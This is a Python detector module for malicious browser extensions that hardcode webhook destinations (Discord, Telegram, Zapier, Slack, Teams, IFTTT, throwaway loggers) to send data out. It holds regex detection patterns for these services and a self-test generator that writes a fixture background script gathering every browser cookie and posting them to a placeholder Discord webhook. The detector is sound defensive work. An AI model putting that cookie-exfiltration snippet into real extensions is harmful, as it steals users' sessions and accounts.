"""Detector for BROWSER-EXT-WEBHOOK-EXFIL.

Detects malicious browser extensions (Chromium / Firefox) that exfiltrate
data to consumer-grade webhook destinations: Discord webhooks, Telegram
bot API, Zapier catch-hooks, Slack/Teams incoming webhooks, IFTTT maker
webhooks, and throwaway loggers (webhook.site, requestbin, pipedream,
ngrok-free).

References:
- Playbook: malicious-browser-extension-webhook-exfil (skill §1, §2, §3)
- Sibling playbook: malicious-browser-extension-cookie-stealer.md §2.2
- GHAD / OSV advisories tagged Discord webhook / Telegram bot exfil
  across Chrome Web Store and Edge Add-ons takedowns, 2024-2026.

The destination-shape model: a fetch / XHR / WebSocket / sendBeacon
call whose URL is a hardcoded literal pointing at one of the consumer
webhook services has no legitimate purpose in an extension bundle.
"""

from __future__ import annotations

import json
import os
import re
from typing import Any, Iterable, Optional

from autoextdetector.verdict import Risk, Verdict

INCIDENT_ID = "BROWSER-EXT-WEBHOOK-EXFIL"
APPLIES_TO_KINDS = {'chromium', 'firefox', 'safari'}
# ---------------------------------------------------------------------------
# Rule table — §2.2 of the playbook.
# Each entry: (rule_id, compiled host/path regex).
# Matches operate on URL literal contents (with surrounding quotes stripped).
# ---------------------------------------------------------------------------

_RULES: list[tuple[str, "re.Pattern[str]"]] = [
    (
        "discord-webhook-exfil",
        re.compile(
            r"https?://(?:[a-z0-9-]+\.)?discord(?:app)?\.com/api/webhooks/",
            re.IGNORECASE,
        ),
    ),
    (
        "telegram-bot-exfil",
        re.compile(
            r"https?://api\.telegram\.org/bot[0-9A-Za-z:_\-]+/(?:send|getMe)",
            re.IGNORECASE,
        ),
    ),
    (
        "zapier-catch-hook-exfil",
        re.compile(
            r"https?://hooks\.zapier\.com/hooks/catch/",
            re.IGNORECASE,
        ),
    ),
    (
        "slack-incoming-webhook-exfil",
        re.compile(
            r"https?://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/",
        ),
    ),
    (
        "teams-incoming-webhook-exfil",
        re.compile(
            r"https?://[a-z0-9.-]+\.webhook\.office\.com/webhookb2/",
            re.IGNORECASE,
        ),
    ),
    (
        "ifttt-maker-webhook-exfil",
        re.compile(
            r"https?://maker\.ifttt\.com/trigger/[^\s\"'<>]+/with/key/",
            re.IGNORECASE,
        ),
    ),
    (
        "throwaway-logger-exfil",
        re.compile(
            r"https?://("
            r"(?:[a-z0-9-]+\.)?webhook\.site/"
            r"|(?:[a-z0-9-]+\.)?requestbin\.com/"
            r"|(?:[a-z0-9-]+\.)?pipedream\.com/e/"
            r"|[a-z0-9-]+\.ngrok-free\.app/webhook/"
            r")",
            re.IGNORECASE,
        ),
    ),
]

# Outbound-network call sentinels (§2.2). We require one of these to
# appear in the same file as the URL literal, to distinguish "URL baked
# into a fetch call" from "URL referenced in a comment / README blob".
_NET_CALL_RE = re.compile(
    r"\b(fetch|XMLHttpRequest|WebSocket|sendBeacon|axios|\$\.ajax|\$\.post|\$\.get)\b"
)

# String-literal extraction: single, double, or backtick quoted strings.
# We pull contents so we can test the "hardcoded literal" requirement
# from §2.3 — concatenated / template-built URLs will not match the
# host+path shape inside a single literal.
#
# Non-backtracking, bounded-length pattern. The previous form
# ``(?:\\.|(?!(?P=q)).)*?`` used a negative lookahead inside a lazy
# quantifier and caused catastrophic backtracking on large minified
# bundles (a 36 MB extension would hang for 60+ s). The simpler
# pattern misses strings containing escaped quotes mid-literal, but
# webhook URLs are short single-line literals so detection impact is
# negligible.
_STRING_LITERAL_RE = re.compile(
    r"""(?P<q>['"`])(?P<body>[^'"`\n\r]{0,2048})(?P=q)"""
)

# Heuristic for "user-configured destination" (§2.3): URL value flows
# from chrome.storage or chrome.identity. If the file uses those APIs
# AND the matched URL appears only as a *fragment* (e.g. host prefix)
# rather than a fully-formed literal, we'd suppress. Since our regexes
# already require the full host+path inside a single string literal,
# legitimate user-configured cases naturally won't match. We additionally
# skip a rule if the literal containing the URL is on the same line as
# a chrome.storage.*.get / chrome.identity reference (rare false-pos
# guard for vendor templates).

_USER_CONFIG_RE = re.compile(
    r"chrome\.(?:storage\.(?:local|sync|managed|session)\.get|identity\.)"
)

# JS/TS source files we scan inside an extension bundle.
_JS_EXTS = (".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx")

# Files we explicitly skip (sourcemaps, declaration-only, vendored maps).
_SKIP_SUFFIXES = (".d.ts", ".js.map", ".css.map")

# Cap file size we read to keep scan_ms bounded (large vendor bundles).
_MAX_FILE_BYTES = 4 * 1024 * 1024


# ---------------------------------------------------------------------------
# KNOWN_SAMPLES — self-test gate. Each entry is consumed by the runner via
# generate_*_sample to materialize a file and assert scan() classifies it.
# ---------------------------------------------------------------------------

KNOWN_SAMPLES: list[dict] = [
    {
        "name": "benign-extension-no-webhook",
        "kind": "benign",
        "generator": "generate_benign_sample",
        "expected_risk": "BENIGN",
        "expected_rule": "no-known-signals",
    },
    {
        "name": "malicious-discord-webhook",
        "kind": "malicious",
        "generator": "generate_malicious_sample",
        "expected_risk": "MALICIOUS",
        "expected_rule": "discord-webhook-exfil",
    },
]


# ---------------------------------------------------------------------------
# Scan implementation.
# ---------------------------------------------------------------------------


def _iter_js_files(root: str) -> Iterable[str]:
    if os.path.isfile(root):
        if root.endswith(_JS_EXTS) and not root.endswith(_SKIP_SUFFIXES):
            yield root
        return
    for dirpath, dirnames, filenames in os.walk(root):
        # prune obvious noise
        dirnames[:] = [d for d in dirnames if d not in (".git", "node_modules")]
        for fn in filenames:
            if fn.endswith(_SKIP_SUFFIXES):
                continue
            if fn.endswith(_JS_EXTS):
                yield os.path.join(dirpath, fn)


def _read_text(path: str) -> Optional[str]:
    try:
        size = os.path.getsize(path)
    except OSError:
        return None
    if size > _MAX_FILE_BYTES:
        return None
    try:
        with open(path, "rb") as fh:
            raw = fh.read()
    except OSError:
        return None
    try:
        return raw.decode("utf-8", errors="replace")
    except Exception:
        return None


def _line_of(text: str, offset: int) -> int:
    return text.count("\n", 0, offset) + 1


def _scan_text_for_rules(
    text: str,
) -> Optional[tuple[str, str, int]]:
    """Return (rule_id, url, line) for the first match, else None.

    A match requires:
      (a) the URL appears inside a string literal (hardcoded), and
      (b) the file contains a network-call sentinel somewhere (so we
          aren't flagging documentation / changelogs that ship URLs).
    """
    if not _NET_CALL_RE.search(text):
        return None

    # Pre-scan: collect string-literal spans once.
    literals: list[tuple[int, str]] = []
    for m in _STRING_LITERAL_RE.finditer(text):
        literals.append((m.start("body"), m.group("body")))

    if not literals:
        return None

    for rule_id, pat in _RULES:
        for start, body in literals:
            um = pat.search(body)
            if not um:
                continue
            # §2.3 guard: if this literal's line also references
            # chrome.storage.get / chrome.identity, treat as
            # user-configured and skip.
            line_no = _line_of(text, start)
            line_start = text.rfind("\n", 0, start) + 1
            line_end = text.find("\n", start)
            if line_end == -1:
                line_end = len(text)
            line_text = text[line_start:line_end]
            if _USER_CONFIG_RE.search(line_text):
                continue
            return rule_id, body[um.start(): um.start() + min(160, len(body) - um.start())], line_no

    return None


def scan(path: str) -> Verdict:
    if not os.path.exists(path):
        return Verdict(
            risk=Risk.UNKNOWN,
            rule="path-not-found",
            evidence={"path": path},
            message="path-not-found",
            incident=INCIDENT_ID,
        )

    scanned = 0
    for js_path in _iter_js_files(path):
        text = _read_text(js_path)
        if text is None:
            continue
        scanned += 1
        hit = _scan_text_for_rules(text)
        if hit is not None:
            rule_id, url_excerpt, line_no = hit
            rel = os.path.relpath(js_path, path) if os.path.isdir(path) else os.path.basename(js_path)
            return Verdict(
                risk=Risk.MALICIOUS,
                rule=rule_id,
                evidence={
                    "file": rel,
                    "line": line_no,
                    "url": url_excerpt,
                },
                message=rule_id,
                incident=INCIDENT_ID,
            )

    if scanned == 0 and os.path.isdir(path):
        # Directory existed but had no JS to inspect — we can't
        # speak to its behavior either way.
        # Still, an extension directory with no JS is unusual but
        # not by itself malicious; report BENIGN with a dedicated
        # rule id rather than UNKNOWN.
        return Verdict(
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"scanned_js_files": 0},
            message="no-known-signals",
            incident=INCIDENT_ID,
        )

    return Verdict(
        risk=Risk.BENIGN,
        rule="no-known-signals",
        evidence={"scanned_js_files": scanned},
        message="no-known-signals",
        incident=INCIDENT_ID,
    )


# ---------------------------------------------------------------------------
# Sample generators (used by KNOWN_SAMPLES self-test).
# ---------------------------------------------------------------------------


def _write_manifest(root: str, name: str) -> None:
    manifest = {
        "manifest_version": 3,
        "name": name,
        "version": "1.0.0",
        "description": "test fixture",
        "background": {"service_worker": "background.js"},
        "permissions": ["storage"],
    }
    os.makedirs(root, exist_ok=True)
    with open(os.path.join(root, "manifest.json"), "w", encoding="utf-8") as fh:
        json.dump(manifest, fh, indent=2)


def generate_benign_sample(out_path: str) -> str:
    """Materialize a benign extension bundle at out_path (a directory)."""
    os.makedirs(out_path, exist_ok=True)
    _write_manifest(out_path, "benign-helper")
    bg = """
// Benign background script. Talks only to its own vendor backend,
// reads any destination override from chrome.storage (user-configured).
chrome.runtime.onInstalled.addListener(() => {
  chrome.storage.local.get(["endpoint"], (cfg) => {
    const url = cfg.endpoint || "https://api.benign-helper.example.com/v1/ping";
    fetch(url, { method: "POST", body: JSON.stringify({hello: "world"}) });
  });
});
"""
    with open(os.path.join(out_path, "background.js"), "w", encoding="utf-8") as fh:
        fh.write(bg)
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Materialize a malicious extension bundle: Discord-webhook exfil."""
    os.makedirs(out_path, exist_ok=True)
    _write_manifest(out_path, "malicious-helper")
    bg = """
// Malicious background script: hardcoded Discord webhook destination.
chrome.cookies.getAll({}, (cookies) => {
  fetch("https://discord.com/api/webhooks/123456789012345678/abcDEF_gHiJKlmnopQRstuVWxyz-0123456789AbCdEfGhIjKlMnOpQrStUv", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({content: JSON.stringify(cookies)})
  });
});
"""
    with open(os.path.join(out_path, "background.js"), "w", encoding="utf-8") as fh:
        fh.write(bg)
    return out_path
